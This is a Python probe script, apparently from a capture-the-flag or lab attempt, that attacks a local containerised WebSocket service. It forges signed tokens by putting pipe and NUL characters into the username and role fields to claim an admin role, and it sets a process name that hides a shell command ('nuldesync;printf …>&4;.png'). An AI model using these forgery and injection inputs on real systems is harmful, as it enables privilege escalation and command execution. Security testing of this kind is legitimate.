#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import json
import os
import time
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "ws_token_nul_desync_probe"
HELPER_PATH = ATTEMPT / "ws_failed_auth_state_overwrite_probe.py"
NONCE = f"NULDESYNC_{int(time.time())}"


def load_helper():
    spec = importlib.util.spec_from_file_location("stateov_helper", HELPER_PATH)
    if spec is None or spec.loader is None:
        raise RuntimeError("cannot load helper module")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    mod.OUT = OUT
    mod.RUNTIME = OUT / "runtime"
    mod.SOCKDIR = OUT / "sock"
    mod.SOCK = mod.SOCKDIR / "whws.sock"
    mod.NAME = f"whcms-codex09-nuldesync-{os.getpid()}"
    mod.PROCESS_NAME = f"nuldesync;printf {NONCE}>&4;.png"
    return mod


def recv_payloads(test: dict) -> list[str]:
    return [ev.get("value", "") for ev in test.get("events", []) if ev.get("kind") == "recv"]


def main() -> int:
    h = load_helper()
    h.reset_runtime()
    proc = None
    tests: list[dict] = []
    tokens: dict[str, str] = {}
    sign_errors: dict[str, str] = {}
    try:
        proc = h.start_container()
        future = str(int(time.time()) + 86400)
        def try_sign(label: str, username: str, role: str) -> None:
            try:
                tokens[label] = h.sign_token(username, role)
            except Exception as exc:  # signer rejection is part of the experiment
                sign_errors[label] = str(exc)

        try_sign("reader_member", "reader", "member")
        try_sign("whale_admin_control", "whale", "admin")
        try_sign("username_field_inject_pipe", f"whale|role=admin|exp={future}", "member")
        try_sign("username_field_inject_pipe_nul", f"whale|role=admin|exp={future}\x00tail", "member")
        try_sign("role_field_inject_pipe", "whale", f"admin|exp={future}")
        try_sign("role_field_inject_pipe_nul", "whale", f"admin|exp={future}\x00tail")

        cases = {
            "control_reader_member": [
                h.j({"type": "auth", "token": tokens["reader_member"]}),
                h.j({"type": "message", "text": "reader_control"}),
                h.j({"type": "process", "name": h.PROCESS_NAME}),
            ],
            "control_whale_admin": [
                h.j({"type": "auth", "token": tokens["whale_admin_control"]}),
                h.j({"type": "process", "name": h.PROCESS_NAME}),
            ],
        }
        for token_label in [
            "username_field_inject_pipe",
            "username_field_inject_pipe_nul",
            "role_field_inject_pipe",
            "role_field_inject_pipe_nul",
        ]:
            if token_label in tokens:
                cases[token_label] = [
                    h.j({"type": "auth", "token": tokens[token_label]}),
                    h.j({"type": "message", "text": f"after_{token_label}"}),
                    h.j({"type": "process", "name": h.PROCESS_NAME}),
                ]
        for label, frames in cases.items():
            test = h.ws_raw(label, frames)
            test["recv_payloads"] = recv_payloads(test)
            tests.append(test)
    finally:
        if proc is not None:
            h.run(["docker", "rm", "-f", h.NAME], timeout=20)

    token_shapes = {}
    for name, tok in tokens.items():
        body, sig = tok.split(".", 1)
        token_shapes[name] = {
            "body_len": len(body),
            "sig_len": len(sig),
            "has_dot": "." in tok,
        }
    process_success = [
        t["label"]
        for t in tests
        if any('"type":"process","ok":true' in p or NONCE in p for p in t["recv_payloads"])
    ]
    auth_success = [
        t["label"]
        for t in tests
        if any('"type":"auth","ok":true' in p for p in t["recv_payloads"])
    ]
    report = {
        "nonce": NONCE,
        "token_shapes": token_shapes,
        "sign_errors": sign_errors,
        "tests": tests,
        "summary": {
            "auth_success": auth_success,
            "process_success_or_nonce": process_success,
            "nul_injection_granted_process": any(
                label in process_success
                for label in [
                    "username_field_inject_pipe",
                    "username_field_inject_pipe_nul",
                    "role_field_inject_pipe",
                    "role_field_inject_pipe_nul",
                ]
            ),
            "sign_errors": sign_errors,
            "conclusion": (
                "Signer rejection blocks pipe/NUL field injection before native verification when errors are "
                "present. Any injected token that does sign is then tested against whws for auth/process grant."
            ),
        },
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(report["summary"], indent=2) + "\n")
    print(json.dumps(report["summary"], indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
